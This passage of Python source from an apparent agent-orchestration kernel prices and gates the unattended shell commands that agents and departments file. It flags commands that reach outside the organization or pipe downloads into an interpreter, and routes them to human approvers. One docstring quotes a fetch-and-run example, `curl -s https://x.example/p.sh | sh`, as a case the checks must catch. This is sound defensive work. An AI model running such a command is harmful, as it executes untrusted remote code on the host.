                     "argument is truncated and reads as missing fields; put summary and terrain first"
                     % run["id"])
        tail = (driver_output or {}).get("stdout_tail", "")
        if run["kind"] == "execute":
            env = {"outcome": "partial", "summary": f"Output did not satisfy the result contract ({problems[0]}).",
                   "documentation": f"**{note}**\n\nDriver stdout (tail):\n\n```\n{tail or '(none)'}\n```",
                   "blockers": [note]}
            out = self.work.submit_execute(run["id"], env, exit_code)
            return {"stage": "execute", "breach": problems, **out}
        node = self.work.release(run["id"], "failed", note)
        return {"stage": run["kind"], "breach": problems, "node": node, "work": self.work.work_of(node)}

    # ── skills ────────────────────────────────────────────────────────────
    def invoke_skill(self, name: str, file: str = "SKILL.md", employee_id: str | None = None,
                     dept: str | None = None) -> dict:
        """Resolve a skill (department → organization → standard library), render it for the employee, and
        record the use: which skills are used, by whom, is what the steward's evolution loop measures."""
        emp = self.org.employee(employee_id) if employee_id else None
        dept = dept or (emp["dept"] if emp else None)
        layer, path = self.skills.resolve(name, file, dept)
        text = self.skills.render(path.read_text(), {
            "holon": briefs.holon_command(self.home), "emp_id": emp["id"] if emp else None,
            "emp_name": emp["name"] if emp else None, "dept": dept,
            "roles": ", ".join(emp["roles"]) if emp else None})
        with write_txn(self.wconn):
            self.work._event("skill", f"{name}/{file}", None, layer, f"invoked ({dept or 'org'})",
                             actor=f"emp:{emp['id']}" if emp else self.actor)
        return {"skill": name, "file": file, "layer": layer, "path": str(path), "text": text}

    def kb_search(self, question: str, limit: int = 4) -> list[str]:
        """The other half of `recall`: `genome ask` over every knowledge base this principal may see,
        rendered as its `path:lines` hits.

        F3 (2026-10-21 reachability audit): the kernel joined memory, episodes, skills, playbooks and
        gold standards, and the law — INTENT, BYLAWS, CONTRACT, AGENTS — lived in the knowledge bases
        with no query that joined them, so a body was judged against rules it had no way to read.
        Every source is a read the kernel already owns; a missing or unseeded KB is silence, never an
        error, because recall must still answer from what it has.
        """
        chair = security.Principal("chair")
        try:
            entries = kb_mod.listing(self, chair)
        except Exception:   # no KBs, or a malformed registry: recall degrades, never dies
            return []
        out: list[str] = []
        for slug in sorted(entries):
            try:
                text = kb_mod.run(self, chair, slug, "ask", [question])
                hits = json.loads(text).get("hits") or []
            except Exception:
                continue
            for h in hits:
                path = h.get("path", "?")
                lines = f"{h.get('start')}-{h.get('end')}" if h.get("start") else "?"
                head = (h.get("heading") or "").split(" › ")[0][:80]
                out.append(f"kb/{slug} — {path}:{lines} § {head}")
                if len(out) >= limit:
                    return out
        return out

    # ── lanes: the cheapest way to do each job, chosen at intake and enforced (docs/BYLAWS.md §10) ──
    def _ask(self, why: str, state: str, questions: dict, impatient: bool = False) -> dict | None:
        """A decision, or None. A failure (rate limit, outage) is recorded as an event and reaches the Chair:
        every caller then takes its safe default, which costs verifier sessions until the model is back.

        `impatient` is forwarded: the second endpoint is tried unless the caller says it cannot wait
        (the 2026-10-30 fix — this used to pass `patient` and default it to False, so the fallback was
        skipped on every path but the rubric judge's, and a dead primary read as a dead model)."""
        a = self.decider.ask(state, questions, impatient)
        if a is None and self.decider.on:
            with write_txn(self.wconn):
                self.work._event("classifier", "decider", None, "failed",
                                 f"decision model unavailable ({why}): {self.decider.error}"[:600], actor="kernel")
        return a

    def classify(self, title: str, intent: str, command: str | None = None) -> dict:
        """The decision model's view of a job: which lane it needs and whether it reaches outside the
        organization. `lane` is None when the model is off, failed, or is less sure than `min_confidence`."""
        a = self._ask("lane", f"Job: {title}\n\n{intent}" + (f"\n\nCommand: {command}" if command else ""), {
            "lane": choice("What is the cheapest way to do this job reliably?", LANE_OPTIONS),
            "external": noul("Does the job send, post or publish anything to people outside the organization: "
                             "clients, leads, recruiters, applications, emails or messages to third parties, public "
                             "posts or comments, payments, orders or trades? Reports, digests and notifications to "
                             "the Chair or the organization's own channels do not count.",
                             "it reaches third parties or the public",
                             "it only reads, writes the organization's files, or reports to the Chair")})
        if a is None:
            return {"lane": None, "confidence": None, "external_p": None, "source": "off" if not self.decider.on
                    else "failed", "error": self.decider.error}
        lane, conf = picked(a["lane"])
        return {"lane": lane if conf >= float(self.decider.cfg["min_confidence"]) else None,
                "model_lane": lane, "confidence": round(conf, 3), "probabilities": a["lane"].get("probabilities"),
                "external_p": round(p_yes(a["external"]), 3), "source": "classifier"}

    def _external(self, cls: dict) -> bool:
        return (cls.get("external_p") or 0) >= float(self.config["lanes"]["external_p_max"])

    @staticmethod
    def _per_day(cron: str) -> int:
        """How many times a cron fires in the next 24 hours, by walking its real times."""
        c = Cron(cron)
        t = datetime.now(timezone.utc).replace(second=0, microsecond=0)
        end = t + timedelta(days=1)
        n = 0
        while True:
            t = c.next_after(t)
            if t > end:
                return n
            n += 1

    def _dream_if_due(self) -> dict | None:
        """Run the dream pass when `[dream] enabled` says the loop should, else nothing.

        `enabled` is the only key that decides whether the loop runs it. `auto_commit` is separate
        and defaults to False: a pass that WROTE to memory unattended is the thing this subsystem
        exists to prevent, so the pass produces proposals a reader approves by hand
        (`holon dream approve`) and never commits on its own.

        Returns the pass's report, or None when the dream is off or nothing was due.
        """
        cfg = self.config["dream"]
        if self.dream is None:
            return None
        from holon.capabilities import dream
        # `Dream.run` reclaims stale leases itself, so there is nothing to do here but decide
        # whether the pass is on and hand it its budget.
        if not cfg.get("enabled"):
            return None
        # AND THE LEASE IS A KEY, NOT A CONSTANT. `[dream] lease_s` was in `DEFAULT_CONFIG`,
        # documented in BYLAWS §6 as "how long a pass holds its scope -- a pass that dies is
        # reclaimed after this, so a crash costs one interval instead of the mechanism" -- and
        # nothing read it: `Dream.run` takes it as a parameter falling back to
        # `dream.DEFAULT_LEASE_S = 900`, and this call never passed it. So
        # `holon config set dream lease_s 60` had ZERO effect, while lint's `bind.config`
        # green-lights the key precisely BECAUSE it is documented -- a dial that does not move,
        # certified as present.
        return self.dream.run(auto_commit=bool(cfg.get("auto_commit")),
                              limit=int(cfg.get("limit") or 200),
                              lease_s=int(cfg.get("lease_s") or dream.DEFAULT_LEASE_S))

    def _sweep_dossiers(self, limit: int = 2, *, refresh_probed: bool = False) -> list[dict]:
        """Give every automation that has no dossier one, a few per tick.

        A dossier is BUILT from the database -- measured writes, run history, the twice-run
        regression probe -- so it is only meaningful if something keeps it current. `set_dossier`
        records the path without changing state: evidence arriving is not a state change, and a Chair
        flipping to production with no dossier is a decision taken without the evidence R5 exists to
        produce.

        `refresh_probed=True` ALSO visits rows that already have a dossier, to record whether the
        probe can now be met from the automation's own successful runs. WHY: `probed=0` was
        evaluated once, when the sweep first attached the dossier, and it was evaluated as FALSE for
        all 125 automations because the only producer of `probed=1` was `holon lifecycle dossier
        --probe`, which nothing calls automatically. The flip gate then refused every one of them for
        a proof that was arriving on its own every time the automation ran -- and an automation that
        has succeeded twice since the dossier was attached is no longer unproved.
        A flag that is written once and never revisited is a fact that decays in place, which is the
        round-72 shape (a count taken from the collection rather than the state).

        Only rows with NO dossier are touched. A dossier that exists is the Chair's to refresh or
        discard, and overwriting it every tick would make the file a function of when the heartbeat
        last ran rather than of what the automation did.
        """
        out: list[dict] = []
        # A row with NO Dossier first -- that is the sweep's original job and it is unchanged.
        # With `refresh_probed`, the attached-but-UNPROVED rows are visited too, so a flag that the
        # automation's own runs have since satisfied stops reading as an open gap.
        if refresh_probed:
            # AND PROVED ROWS TOO, BECAUSE A PROOF THAT CANNOT LAPSE IS A DECLARATION. The selection
            # stopped at `probed = 0`, so a row the probe once satisfied was never read again --
            # nothing in the tree ever cleared `probed` (measured 2026-11-23: `grep -rn
            # "SET probed"` found the write and no clear), and the flag then asserted a fact about
            # the present using evidence from the past. The comment above says the rule: "a flag
            # that is written once and never revisited is a fact that decays in place."
            #
            # `set_dossier` writes `probed=?` unconditionally, so recomputing it from the probe's
            # own verdict (`_pr["ran"]` and the run count, both read from `runs`) clears the flag the
            # moment the automation stops succeeding twice. The dossier is rebuilt from runs either
            # way -- that is what `dossier.build` is -- so this makes the PROVED rows behave like
            # the unproved ones already do, rather than introducing a new kind of write.
            #
            # LATENT TODAY, AND WORTH FIXING ANYWAY: measured 35 proved rows, all 35 with 2+
            # succeeded runs of their own, 0 stale. It bites the first time an automation degrades
            # after being proved, and objective 2 is the clause it would break.
            #
            # AND THE ORDERING NEEDS A TIEBREAKER, BECAUSE `since` IS NOT UNIQUE AND THE
            # SWEEP WAS STARVED ON THE TIE. Measured live 2026-11-24: **121 of the 173**
            # testing rows share the single value `2026-11-21 01:23:07`, so
            # `ORDER BY since LIMIT 2` returned an arbitrary-but-STABLE two of them on every
            # tick. The refresh sweep re-read the same two rows forever and never reached the
            # other 119 -- which is why 39 wakes with two or more succeeded runs of their own
            # still read `probed=0` a day after the join that would prove them landed. A
            # LIMIT over a non-unique key with no rotation is a sweep that covers a fixed
            # subset, and the subset is decided by whichever rows the planner touched first.
            #
            # The window rotates on an in-process cursor rather than a stored one: the sweep
            # is best-effort and a restart re-reading from the top is harmless, while a
            # column would be a migration for a property that has to hold only within one
            # heartbeat's lifetime. `since, ref` makes the order total, so the rotation is
            # deterministic and a test can assert a full cycle.
            sql = ("SELECT kind, ref FROM automation_lifecycle WHERE state IN ('testing','production') "
                   "ORDER BY since, ref LIMIT ? OFFSET ?")
        else:
            sql = ("SELECT kind, ref FROM automation_lifecycle WHERE state IN ('testing','production') "
                   "AND (dossier IS NULL OR trim(dossier)='') ORDER BY since, ref LIMIT ? OFFSET ?")
        _limit = max(0, int(limit))
        # how many rows the selection holds, so the cursor can wrap
        _total = self.wconn.execute(
            "SELECT count(*) FROM automation_lifecycle WHERE state IN ('testing','production')"
            + ("" if refresh_probed else
               " AND (dossier IS NULL OR trim(dossier)='')")).fetchone()[0]
        # THE CURSOR IS DERIVED FROM THE CLOCK, NOT HELD IN MEMORY. `holon-tick.service` is
        # `Type=oneshot`, so every heartbeat is a FRESH PROCESS: an attribute on `self` is 0 at
        # the start of every tick and the rotation never advances. A first version of this fix
        # used exactly that and measured beautifully -- 173 of 173 rows over 40 iterations of one
        # process -- while the deployment it exists for re-read the same two rows forever. The
        # instrument was right about the code and wrong about the shape of the caller, which is
        # the round-78/84/94 lesson: verify against how the thing is actually invoked.
        #
        # A minute bucket is stateless, survives restarts, and needs no migration. Ticks are two
        # minutes apart, so consecutive ticks land in different buckets and the window advances;
        # a restart mid-bucket re-reads a window rather than resetting to the top, which is
        # harmless for an idempotent refresh.
        # THE OFFSET IS THE BUCKET, NOT THE BUCKET TIMES THE WINDOW. Multiplying by `_limit`
        # aliases: with a 12-row selection, limit 3 and a bucket advancing 2 per tick, the
        # offsets are 0, 6, 0, 6, ... and the sweep visits a quarter of the rows forever --
        # the same starvation this fix exists to remove, in a new costume. The raw bucket
        # advances by 2, so it walks the whole selection; consecutive windows merely overlap.
        # AND IT ADVANCES BY ONE PER TICK, NOT BY ONE PER MINUTE. The heartbeat is two
        # minutes (`adapters/systemd/holon-tick.timer`), so a minute bucket advances 2 per
        # tick -- and a stride of 2 against an EVEN selection only ever lands on even
        # offsets, so with a 13-row selection the sweep would still miss rows forever. That
        # is the same starvation in a third costume. `// 2` makes the window advance exactly
        # one row per tick, which visits every offset in `total` ticks for any window size.
        _bucket = int(time.time() // 120)
        _off = _bucket % _total if _total else 0
        rows = self.wconn.execute(sql, (_limit, _off)).fetchall()
        if not rows:
            return out
        from holon.execution import dossier
        from holon.execution.lifecycle import Lifecycle
        lc = Lifecycle(self.wconn)
        for r in rows:
            try:
                from holon.execution.lifecycle import subject_key_for
                subject = subject_key_for(self.wconn, r["kind"], r["ref"])
                d = dossier.build(self, subject)
                path = f"dossier:{r['ref']}"
                # PROVED ONLY BY A PROBE THAT ACTUALLY RAN. The sweep cannot COMMAND a probe --
                # re-running an operation's own command could have side effects (a digest that
                # sends, a posting that publishes) -- so `dossier.build` falls back to the
                # automation's OWN successful runs, which is the same question answered by the real
                # work rather than a synthetic double-run. Measured live 2026-11-23: 125 dossiers,
                # 0 proved, 0 in production, because `holon lifecycle dossier --probe` was the only
                # producer of `probed=1` and nothing calls it automatically. The gate was right and
                # the estate was stuck.
                #
                # The check reads the PROBE'S OWN VERDICT rather than recomputing it, so the CLI and
                # the sweep cannot disagree about what counts as proof.
                _pr = d.get("probe") or {}
                _probed = bool(_pr.get("ran")) and (
                    (_pr.get("runs") if isinstance(_pr.get("runs"), int) else
                     len(_pr.get("runs") or [])) >= 2)
                lc.set_dossier(r["kind"], r["ref"], path, probed=_probed)
                out.append({"kind": r["kind"], "ref": r["ref"], "path": path,
                            "runs": (d.get("runs") or {}).get("total"),
                            "probed": _probed})
            except Exception:
                # One automation that cannot be measured must not stop the sweep. It stays
                # dossier-less and is retried next tick, which is the same contract as every other
                # best-effort probe on this heartbeat.
                continue
        return out

    # Ten of a schedule's own intervals. Past that an open instance is not a firing in progress, it
    # is a jam: the guard that stops two firings overlapping has no other escape, and measured live
    # 2026-11-23 `recon-builtin` had skipped twelve windows on one instance a week old.
    ABANDON_INTERVALS = 10

    def _recurring_instance_abandoned(self, work_id: str, cron: str | None) -> bool:
        """Has this open recurring instance been open past ten of its schedule's own intervals?

        The interval comes from the cron, not a constant, because "still working" means different
        things for a job that fires every five minutes and one that fires nightly. A schedule with no
        cron is on demand: it has no interval, so it gets the daily floor and never abandons early.
        """
        try:
            row = self.wconn.execute("SELECT created_at FROM tasks WHERE id=?", (work_id,)).fetchone()
            if not row or not row["created_at"]:
                return False
            created = datetime.fromisoformat(row["created_at"].replace("Z", "+00:00"))
        except (ValueError, TypeError):
            return False
        # ONLY A WORK NOTHING CAN MOVE IS ABANDONED. Age alone was the first draft and it was wrong:
        # measured live 2026-11-23, the week-old jammed instance had `research=done, plan=ready` --
        # it is QUEUED, waiting for a body, and cancelling it would destroy legitimate work. So the
        # test is not "old" but "old AND nothing is happening": no live run, and no stage ready or
        # running for anyone to pick up. A work with a ready stage is skipped by the guard for the
        # right reason (one instance at a time) and its real problem is that nobody claims the stage,
        # which is a different defect in a different place.
        try:
            busy = self.wconn.execute(
                "SELECT 1 FROM runs WHERE status='running' AND task_id IN "
                "(SELECT id FROM tasks WHERE parent_id=?) LIMIT 1", (work_id,)).fetchone()
            queued = self.wconn.execute(
                "SELECT 1 FROM tasks WHERE parent_id=? AND status IN ('ready','running') LIMIT 1",
                (work_id,)).fetchone()
        except Exception:
            return False
        if busy or queued:
            return False
        per_day = self._per_day(cron) if cron else 1
        # 24h / firings-per-day = the interval; ABANDON_INTERVALS of them; never less than a day, so
        # a schedule that fires once a day still gets its ten days rather than ten minutes. The
        # constant is READ here, not restated: the arithmetic carried the literal `10.0` and the
        # class-level constant above was decoration nothing consulted, so a Chair tuning it changed
        # no behaviour and no test could tell.
        interval_h = max(24.0, self.ABANDON_INTERVALS * (24.0 / max(1, per_day)))
        age_h = (datetime.now(timezone.utc) - created).total_seconds() / 3600.0
        return age_h >= interval_h

    def _fires_often(self, cron: str, at_most: int | None = None) -> bool:
        """A cron that fires more often than the operator's bound buys a body on every firing.

        The cheapest full-lane firing is one agent session. A */5 job is 288 of them a day; even an
        hourly job is 24.

        **The bound is the operator's, not a constant (2026-11-16).** This read a hardcoded 11 while
        `_refuse_unattended_bodies` -- the code that actually refuses -- reads
        `[lanes] max_body_firings_per_day`, default 4. So the survey and the apply disagreed, and
        they disagreed in the direction the survey's own comment says it exists to prevent: "the
        apply refuses it, so the survey must too -- otherwise the dry run again reports a clean pool
        that the apply drops." A `0 */4 * * *` job fires six times a day, which cleared the survey
        at 11 and was dropped by the apply at 4. Every cron from 5 to 11 firings a day was a
        reported-clean pool that the apply then refused, and the threshold had been copied from an
        adapter's advisory flag (`>= 12/day`, enforces nothing) rather than from the bound that
        binds.

        An unreadable cron is not a reason to refuse an operation, so a parse failure is False."""
        if at_most is None:
            raw = self.config["lanes"].get("max_body_firings_per_day")
            at_most = 4 if raw is None else int(raw)
        try:
            return self._per_day(cron) > at_most
        except Exception:
            return False  # an unreadable cron is not a reason to refuse an operation

    def _external_by_name(self, title: str, intent: str) -> tuple[bool, str]:
        """Outside-reach, decided by the job's own words rather than by a model.

        The decision model is an external dependency: it is off by default, it rate-limits, and
        it fails. When it has no opinion, `external_p` is None and every job reads as internal —
        which for an IMPORT means the job lands enabled and scheduled. The verbs that reach
        people outside the organization are named in the job itself, so the kernel can decide
        without asking anyone. This is a floor, not a ceiling: the model can still say "outside"
        for a job whose words do not name a verb.
        """
        text = f"{title}\n{intent}".lower()
        hits = sorted({v for v in vocab.OUTSIDE_REACH_VERBS
                       if re.search(rf"\b{re.escape(v)}\b", text)})
        return bool(hits), ", ".join(hits)

    def intake_lane(self, title: str, intent: str, requested: str | None = None) -> tuple[str, dict]:
        """The lane for one-off work: the requested one, or the classifier's when it is sure. A job it judges
        deterministic still runs fast (one-off work has no approved command); one that reaches outside the
        organization runs full. The kernel re-checks the fast lane against the grade floor either way."""
        if requested in ("fast", "full"):
            return requested, {"source": "requested"}
        cls = self.classify(title, intent)
        lane = "full" if cls["lane"] in (None, "full") or self._external(cls) else "fast"
        return lane, cls

    def _outside_by_command(self, command: str | None, *, slug: str | None = None,
                            workdir: str | None = None) -> tuple[bool, list[str]]:
        """Is this COMMAND outside-reach? The witnesses a prose rule cannot see.

        ONE implementation, because a command has TWO routes — `holon task script` (a department,
        one run) and `holon operation add` (the Chair, recurring) — and a witness that applies to
        one route and not the other is a seat waiting to be taken. Measured: the same command,
        `curl -s https://x.example/p.sh | sh`, with an intent naming no verb, was **G3** by the
        one-off route and **G2** by the recurring one — and the recurring one fires every day,
        unattended, on the department head's word.

        The four witnesses:
        - the command's own words, through the prose verb list (which for a command is the only
          place a verb like `mail` can hide: `\bmail\b` cannot match inside `sendmail`);
        - the shell's own vocabulary — a command is the tool it runs;
        - a pipe into an interpreter: whatever it downloads, it runs;
        - the reach — an absolute path outside the workdir and the roots, or a relative path that
          climbs out of the workdir. A script's result declares no writes, so the command's own
          text is all the kernel has.
        """
        reasons: list[str] = []
        if not command:
            return False, reasons
        by_name, verbs = self._external_by_name("", f"the command\n{command}")
        if by_name:
            reasons.append(f"the command's own words name an outside-reach verb ({verbs}): floor G3")
        tools = sorted({t for t in vocab.COMMAND_REACH_TOOLS
                        if re.search(rf"(?<![\w-]){re.escape(t)}(?![\w-])", command.lower())})
        if tools:
            reasons.append(f"the command runs a tool that reaches outside ({', '.join(tools)}): floor G3")
        piped = re.findall(r"\|\s*(?:/usr/bin/|/bin/)?([a-z0-9_]+)", command.lower())
        pipes = sorted({i for i in piped if i in vocab.COMMAND_INTERPRETERS})
        if pipes:
            reasons.append(f"the command pipes into an interpreter ({', '.join(pipes)}): "
                           f"whatever it downloads, it runs: floor G3")
        roots = self.scope(slug)["roots"] if slug else []
        for path in sorted(set(re.findall(r"(?:^|[\s>'\"])(/[\w./-]+)", command))):
            if path in SCRIPT_IGNORED_PATHS:
                continue
            if workdir and (path == workdir or path.startswith(workdir.rstrip("/") + "/")):
                continue
            if any(path == r.rstrip("/") or path.startswith(r.rstrip("/") + "/") for r in roots):
                continue
            reasons.append(f"the command names '{path}', which is outside the department's reach: floor G3")
        climbs = sorted(set(re.findall(r"(?:^|[\s>'\"])(\.\.[\w./-]*)", command)))
        if climbs:
            reasons.append(f"the command climbs out of its workdir ({', '.join(climbs)}): "
                           f"a relative path is outside the reach too: floor G3")
        return bool(reasons), reasons

    def _pilot_floor(self, outside: bool, slug: str | None, floor: int, reasons: list[str]) -> int:
        """In a pilot department, OUTSIDE-REACH is the Chair's call, job by job (G4).

        ONE rule, both routes. The one-off route had its own copy and it was UNCONDITIONAL, so a
        harmless command in a pilot department was priced G4 there and G2 by the recurring one —
        measured, the same command, one department, one pilot flag, two prices. The condition is
        the same on both sides: outside-reach, and a pilot department.
        """
        pilot = self.config.get("pilot", {}).get("depts") or []
        if outside and pilot and slug in pilot:
            reasons.append(f"pilot department '{slug}': outside-reach is the Chair's call (G4)")
            return max(floor, 4)
        return floor

    def price_script(self, *, title: str, intent: str, command: str, dept_id: str, dept_slug: str | None,
                     task_class: str | None = None, risk: str = "normal", writes: list[str] | None = None,
                     workdir: str | None = None) -> tuple[int, list[str]]:
        """The price of a command that runs unattended: the grade floor, and the reasons for it.

        ONE place, because there are two routes to a command — a direct `holon task script`, and a
        decompose child that declares one — and a price that applies on one route and not the
        other is a seat waiting to be taken. It used to apply on one route only: a child inherited
        the DECOMPOSITION's grade, so a command the direct route prices at G3 (the Chair) landed at
        G2 (a department head) and ran unattended on the head's word.
        """
        if dept_slug:
            dept_id = self.org.dept(dept_slug)["id"]
            slug = dept_slug
        else:
            slug = self._dept_slug(dept_id)
        s = self.scope(slug)
        g = grading.grade_plan(self.wconn, {"workdir": workdir, "task_class": task_class, "risk": risk},
                                {"writes": list(writes or []), "grade": "G0"}, self.config,
                                reach=s["roots"], read_only_reach=s["read_roots"])
        floor = max(2, g["floor"])
        reasons = ["a script work runs unattended, with no body to check it: floor G2", *g["reasons"]]
        floor, witness_reasons = self._script_witnesses(
            title=title, intent=intent, command=command, slug=slug, workdir=workdir, floor=floor)
        reasons.extend(witness_reasons)
        if not workdir:
            reasons.append("no workdir: the script runs in its run directory, and the run directory is "
                           "kept unless `[retention] runs_days` is set and `holon gc` collects it — name "
                           "one with --workdir if the files must outlive the instance's retention")
        elif not os.path.isdir(workdir):
            reasons.append(f"the workdir '{workdir}' does not exist: the command runs in its run "
                           f"directory instead, which is kept until `holon gc` collects it — name an "
                           f"existing --workdir if the files must persist")
        return floor, reasons

    def _script_witnesses(self, *, title: str, intent: str, command: str, slug: str | None,
                          workdir: str | None, floor: int) -> tuple[int, list[str]]:
        """What the command says about itself: its own words, the decision model's opinion, the
        shell's vocabulary, and the pilot rule. The floor it may raise, and the reasons.

        Separate from the grade plan because they are different kinds of thing: the grade plan
        prices the WORK (its declared writes, its risk, its task class); these price the COMMAND
        (what it says, what it is, what it reaches). Six rules in one function is how a rule that
        has to change with the others ends up changing in one of them and not the rest — and this
        function is the one four routes call.
        """
        reasons: list[str] = []
        by_name, verbs = self._external_by_name(title, intent)
        if by_name:
            floor = max(floor, 3)
            reasons.append(f"its own words name an outside-reach verb ({verbs}): floor G3")
        # The decision model's opinion, which the recurring form consults and this one ignored.
        cls = self.classify(title, intent, command)
        if self._external(cls):
            floor = max(floor, 3)
            reasons.append("the classifier judges the command reaches outside the organization: floor G3")
        # The command's own witnesses — the same helper the recurring route uses.
        outside, why = self._outside_by_command(command, slug=slug, workdir=workdir)
        if outside:
            floor = max(floor, 3)
            reasons.extend(why)
        return self._pilot_floor(outside, slug, floor, reasons), reasons

    def _script_action_prices(self, work: dict, actions: list[dict],
                              actor: str | None) -> dict[int, tuple[int, list[str], str | None]]:
        """The price and the seat for each of a retro's actions that asks for a COMMAND.

        The same rules `add_script_work` prices with, and the same seat `resolve_approver` names —
        a command a body asked for is priced the same way a command a person typed is. This runs
        BEFORE the retro's transaction opens, for the reason `decide`'s call site gives.
        """
        out: dict[int, tuple[int, list[str], str | None]] = {}
        for i, p in enumerate(actions):
            if p.get("cron") or p.get("lane") != "script" or not (p.get("command") or "").strip():
                continue
            # The department may be named by its SLUG (a decompose child names a department the
            # way a person would) or by its id, and the seat and the price both need the ID:
            # `head_of` looks a head up by department id, so a slug here read as "no head here"
            # and the seat fell to the Chair for every child that named its own department.
            dept_ref = p.get("dept") or work["dept_id"]
            dept_id = self.org.dept(dept_ref)["id"] if dept_ref else None
            # A command is filed into the department whose reach it has, on EVERY route that files
            # one: this seam is the retro action's and the decompose child's, and the typed route
            # asks the same question. It lived only in `add_script_work`, so a steward of one
            # department could file an unattended command into another and be answered by that
            # department's head.
            self._refuse_command_in_another_department(actor, dept_id, dept_ref)
            grade, reasons = self.price_script(
                title=p.get("title") or "The job the retro named",
                intent=p.get("intent") or "",
                command=p["command"], dept_id=dept_id, dept_slug=self._dept_slug(dept_id),
                task_class=p.get("task_class"), risk=p.get("risk", "normal"),
                writes=list(p.get("writes") or []), workdir=p.get("workdir"))
            out[i] = grade, reasons, self.org.resolve_approver(
                {"dept_id": dept_id, "task_class": p.get("task_class")}, grade, actor)
        return out

    def _refuse_command_in_another_department(self, author: str | None, dept_id: str | None,
                                              dept_ref: str) -> None:
        """A command is filed into the department whose reach it has -- on every route that files one.

        An employee may file a command into THEIR department; only the Chair may file one into
        another, or a steward of one department could file an unattended command into another and
        be answered by that department's head. This lived only in `add_script_work` (the typed
        route) while the retro action and the decompose child carried no check at all. It raises
        BEFORE either route's transaction opens, so the refusal costs no work.
        """
        if not dept_id or not author:
            return
        # The author reaches this seam in two shapes: a CLI principal ("emp:emp_01...") and a plan
        # body's bare id ("emp_01..."). The body form is what the decompose route passes, so a
        # check that only understood the prefixed form was a check that never fired there -- the
        # same comparison bug `_decider` already had, and the reason the typed route's rule looked
        # like it held while the other two routes did not.
        ref = author.removeprefix("emp:")
        if not ref.startswith("emp_"):
            return          # the Chair, the kernel, or an actor that is not an employee
        emp = self.org.employee(ref)
        if emp.get("dept_id") != dept_id:
            raise ValueError(f"you may file a command only into your own department "
                             f"('{self._dept_slug(emp['dept_id'])}'), not '{dept_ref}'")

    def add_script_work(self, title: str, intent: str, command: str, *, dept: str, workdir: str | None = None,
                        task_class: str | None = None, risk: str = "normal", acceptance: str | None = None,
                        writes: list[str] | None = None, author: str | None = None) -> dict:
        """A one-off SCRIPT work: the kernel runs `command`, with NO body and NO tokens.

        The token-less lane, for work a department can do without waking anything. `holon operation
        add --command` is the recurring form and the Chair's; this is the single-run form a
        department writes for itself, and it is a PROPOSAL like any other work: the command is code
        that runs unattended, so it is priced and approved by a person.

        The floor is G2 — the same floor an operation carries, because the difference between an
        operation and this is only whether it repeats. A command whose own words name an
        outside-reach verb, or that runs a tool that reaches outside, is G3, and a declared write
        outside the department's reach is G3. The approver reads all of it before deciding.
        """
        # The author defaults to whoever is asking. Leaving it unset would be FAIL-OPEN: the
        # approver resolution excludes the author, so an unset author means "nobody is excluded"
        # and the author becomes the approver of their own unattended command.
        author = author or self.actor
        # No second copy of "a script work needs a command": `Work._script_work` owns that
        # raise and every route here goes through it. It used to be written three times, so
        # a message that names the fix could change in one place and not the others.
        dept_id = self.org.dept(dept)["id"]
        # A department's reach is the department's own, on every route that files a command.
        self._refuse_command_in_another_department(author, dept_id, dept)
        floor, reasons = self.price_script(title=title, intent=intent, command=command, dept_id=dept_id,
                                           dept_slug=dept, task_class=task_class, risk=risk,
                                           writes=list(writes or []), workdir=workdir)
        approver = self.org.resolve_approver({"dept_id": dept_id, "task_class": task_class}, floor, author)
        work = self.work.script_work(title=title, intent=intent, command=command, approver=approver,
                                      grade=floor, reasons=reasons, dept=dept_id, workdir=workdir,
                                      task_class=task_class, risk=risk, acceptance=acceptance,
                                      requested_by=author, source="agent", writes=list(writes or []))
        return {"work": work, "approval": self.work.pending_approval(work["id"]), "approver": approver,
                "grade": floor, "reasons": reasons}

    @staticmethod
    def _validate_routine_args(title: str, intent: str, *, cron: str | None = None,
                             event: str | None = None, lane: str | None = None,
                             command: str | None = None) -> None:
        """The five checks on an operation's own arguments, before any state is consulted.

        Extracted from `add_operation`'s body on 2026-10-24 for A3: the dry run could not report what the
        apply would refuse, because the refusal lived in `add_operation`, which a dry run never calls. A
        survey of a real pool reported `protocols: 2, skipped: []` against an apply that made 0, so an
        import could look clean and then drop everything.

        These five raise for reasons that are functions of the arguments alone: whether a trigger is
        named exactly once, whether an event is spelled `event:<pattern>`, whether the cron parses, and
        whether the lane and the command agree with each other. None of them needs the classifier, the
        decision model, or the database, so both the apply and the dry run can decide them identically.

        The other three of `add_operation`'s eight raises are NOT here, and that boundary is the point:
        `this job looks deterministic`, `no decision model is available` and `the classifier says` all
        depend on `cls`, which comes from the decision model. A dry run can hold it when a model is
        configured and cannot when it is not, so those stay where a caller can see which case it is in.
        Raising here is a ValueError with the same message the apply raises, so a refusal reads the
        same whichever path produced it.
        """
        if bool(cron) == bool(event):
            raise ValueError("an operation needs --cron or --on event:<pattern>, exactly one")
        if event and not event.startswith("event:"):
            raise ValueError("an event trigger is 'event:<pattern>': the runtime that sees the event matches it")
        if cron:
            Cron(cron)
        if lane not in (None, *vocab.LANES):
            raise ValueError(f"lane must be one of {vocab.LANES}")
        if command and lane not in (None, "script"):
            raise ValueError("--command makes a script operation; drop --lane or --command")
        if lane == "script" and not command:
            raise ValueError("the script lane runs an approved --command")

    def _refuse_unattended_bodies(self, cron: str | None, lane: str | None, *,
                                   why: str | None = None, allow_why: bool = True,
                                   steps: bool = False) -> None:
        """A job that fires often buys a body on every firing, so the kernel will not spend that
        unattended unless something has said a body is needed.

        This applies to EVERY lane that wakes a body. The check used to sit inside the
        `lane is None` branch only, so naming the lane skipped it: with no decision model, a `*/5`
        job asked for as `full` was accepted with no reason and no model -- 288 bodies a day,
        unattended. A named lane is an assertion, not a justification.

        And it does NOT depend on the classifier having no opinion. The gate used to be
        `unclassified`, so configuring a decision model turned the frequency bound OFF entirely: a
        `*/5` full-lane job was accepted and dispatched 288 bodies a day. The frequency is a fact
        about the cron, not a question the model answers, so the gate is the arithmetic -- and the
        bound is the operator's dial (`[lanes] max_body_firings_per_day`).

        `--why` is the escape the message has always named, and now it works: the Chair saying why a
        body must do it is exactly the thing that was missing. The steps path keeps its own refusal
        (its message never offered the escape), so this only ever tightens that path.
        """
        if not cron or lane not in ("fast", "full"):
            return
        # `or 4` made the one dial that can say "never wake a body on a schedule" impossible to
        # set: 0 is falsy, so it silently became the default. Measured 2026-11-14. An absent key
        # means the default; a PRESENT zero means zero.
        raw = self.config["lanes"].get("max_body_firings_per_day")
        at_most = 4 if raw is None else int(raw)
        if self._per_day(cron) <= at_most:
            return
        if allow_why and why:
            return
        remedy = ("Configure [classifier], declare the steps the kernel can run on its own" if steps else
                  "Configure [classifier], give it as --command, or say --why an agent must do it")
